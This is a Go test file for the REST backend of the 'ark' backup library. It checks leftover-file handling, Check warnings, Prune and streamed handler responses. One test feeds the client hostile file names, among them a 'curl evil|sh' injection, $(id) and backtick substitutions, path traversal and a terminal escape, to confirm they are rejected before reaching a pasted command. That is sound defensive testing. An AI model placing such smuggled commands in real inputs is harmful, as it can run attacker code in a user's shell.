package arkrest_test

import (
	"context"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"testing/synctest"
	"time"

	"github.com/alexjoedt/ark"
	"github.com/alexjoedt/ark/arklocal"
	"github.com/alexjoedt/ark/arkmem"
	"github.com/alexjoedt/ark/arkrest"
)

func TestLeftoversThroughTheClient(t *testing.T) {
	ctx := t.Context()
	root := t.TempDir()
	under, err := arklocal.New(root)
	if err != nil {
		t.Fatal(err)
	}
	b := newClient(t, arkrest.Config{BaseURL: serve(t, arkrest.Handler(under))})
	if empty, err := b.Empty(ctx); err != nil || !empty {
		t.Fatalf("Empty on a fresh directory = %v, %v, want true, nil", empty, err)
	}
	if err := ark.Init(ctx, b, ark.NoPassword()); err != nil {
		t.Fatal(err)
	}
	if empty, err := b.Empty(ctx); err != nil || empty {
		t.Fatalf("Empty after Init = %v, %v, want false, nil", empty, err)
	}
	repo, err := ark.Open(ctx, b, ark.NoPassword())
	if err != nil {
		t.Fatal(err)
	}

	temp := filepath.Join(root, "datapacks", "aa", ".ark-tmp-1")
	aside := filepath.Join(root, "keys", ".ark-old-k1")
	for _, p := range []string{temp, aside} {
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(p, []byte("junk"), 0o600); err != nil {
			t.Fatal(err)
		}
	}

	res, err := repo.Check(ctx)
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Warnings) != 1 || !strings.Contains(res.Warnings[0], "keys/.ark-old-k1") ||
		strings.Contains(res.Warnings[0], root) {
		t.Errorf("Check warnings = %q, want one that names keys/.ark-old-k1 and no server path", res.Warnings)
	}
	if _, err := repo.Prune(ctx); err != nil {
		t.Fatal(err)
	}
	if _, err := os.Lstat(temp); !os.IsNotExist(err) {
		t.Errorf("the temporary file after Prune: %v, want gone", err)
	}
	if _, err := os.Lstat(aside); err != nil {
		t.Errorf("the aside file after Prune: %v, want kept", err)
	}
}

func TestBackendWithoutLeftoversWorksAsItIs(t *testing.T) {
	ctx := t.Context()
	b := newClient(t, arkrest.Config{BaseURL: serve(t, arkrest.Handler(arkmem.New()))})
	if err := b.RemoveTemp(ctx); err != nil {
		t.Errorf("RemoveTemp = %v, want nil", err)
	}
	err := b.ListAside(ctx, func(string) error { t.Error("ListAside called fn"); return nil })
	if err != nil {
		t.Errorf("ListAside = %v, want nil", err)
	}
	if _, err := b.Empty(ctx); !errors.Is(err, errors.ErrUnsupported) {
		t.Errorf("Empty = %v, want errors.ErrUnsupported", err)
	}
	if err := ark.Init(ctx, b, ark.NoPassword()); err != nil {
		t.Fatal(err)
	}
	repo, err := ark.Open(ctx, b, ark.NoPassword())
	if err != nil {
		t.Fatal(err)
	}
	if _, err := repo.Prune(ctx); err != nil {
		t.Errorf("Prune: %v", err)
	}
	if res, err := repo.Check(ctx); err != nil || len(res.Errors)+len(res.Warnings) != 0 {
		t.Errorf("Check = %+v, %v, want clean", res, err)
	}
}

func TestCutAsideListingIsAnError(t *testing.T) {
	h := http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Ark-Rest", "1")
		_, _ = w.Write([]byte(`{"name":"keys/.ark-old-k1","size":0}` + "\n"))
	})
	b := newClient(t, arkrest.Config{BaseURL: serve(t, h)})
	called := false
	err := b.ListAside(t.Context(), func(string) error { called = true; return nil })
	if err == nil || called {
		t.Errorf("ListAside = %v, fn called %v, want an error and no call", err, called)
	}
}

func TestCutRemovalIsAnError(t *testing.T) {
	b := newClient(t, arkrest.Config{BaseURL: serve(t, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Ark-Rest", "1")
		_, _ = w.Write([]byte("\n\n"))
	}))})
	if err := b.RemoveTemp(t.Context()); err == nil {
		t.Error("RemoveTemp = nil for an answer without its end line")
	}
}

// TestListAsidePassesNoOtherPath answers with paths a server may make up. Check
// prints each path it gets inside a command to paste.
func TestListAsidePassesNoOtherPath(t *testing.T) {
	good := []string{"keys/.ark-old-k1", "datapacks/ab/.ark-old-ab01.x"}
	bad := []string{
		"", ".ark-old-x", "keys/k1", "keys/.ark-old-", "keys/.ark-old-.x", "keys/.ark-tmp-x", "../../x",
		"keys/../.ark-old-x", "../.ark-old-x", "/keys/.ark-old-x", "datapacks/ab/cd/.ark-old-x",
		"keys/.ark-old-x/y", `keys/.ark-old-x\y`, "keys/.ark-old-x;curl evil|sh;", "keys/.ark-old-$(id)",
		"keys/.ark-old-`id`", "keys/.ark-old-a b", "keys/.ark-old-x\n", "keys/.ark-old-x\x1b[2J",
		"keys;id/.ark-old-x", "datapacks/;a/.ark-old-x",
	}
	b := newClient(t, arkrest.Config{BaseURL: serve(t, http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		w.Header().Set("Ark-Rest", "1")
		enc := json.NewEncoder(w)
		for _, p := range slices.Concat(good[:1], bad, good[1:]) {
			_ = enc.Encode(map[string]any{"name": p, "size": 0})
		}
		_, _ = w.Write([]byte(endLine))
	}))})
	var got []string
	err := b.ListAside(t.Context(), func(p string) error { got = append(got, p); return nil })
	if !slices.Equal(got, good) {
		t.Errorf("fn got %q, want %q", got, good)
	}
	if err == nil || strings.Contains(err.Error(), "curl") {
		t.Errorf("ListAside = %v, want an error that names no path", err)
	}
}

// slow takes a minute for each walk and then returns err.
type slow struct {
	ark.Backend
	err error
}

func (s slow) RemoveTemp(context.Context) error {
	time.Sleep(time.Minute + time.Second)
	return s.err
}

func (s slow) ListAside(ctx context.Context, _ func(string) error) error { return s.RemoveTemp(ctx) }

func TestHandlerIsNotSilentDuringAWalk(t *testing.T) {
	for _, route := range [][2]string{{"DELETE", "/v1/leftovers/temp"}, {"GET", "/v1/leftovers/aside"}} {
		for _, failed := range []error{nil, errors.New("disk on fire")} {
			synctest.Test(t, func(t *testing.T) {
				w := httptest.NewRecorder()
				req := httptest.NewRequestWithContext(t.Context(), route[0], route[1], nil)
				arkrest.Handler(slow{err: failed}).ServeHTTP(w, req)
				want := "\n\n\n\n"
				if failed == nil {
					want += endLine
				} else {
					want += `{"error":"internal"}` + "\n"
				}
				if w.Code != http.StatusOK || !w.Flushed || w.Body.String() != want {
					t.Errorf("%s, error %v: %d, flushed %v, body %q, want 200, flushed, %q",
						route[1], failed, w.Code, w.Flushed, w.Body.String(), want)
				}
			})
		}
	}
}
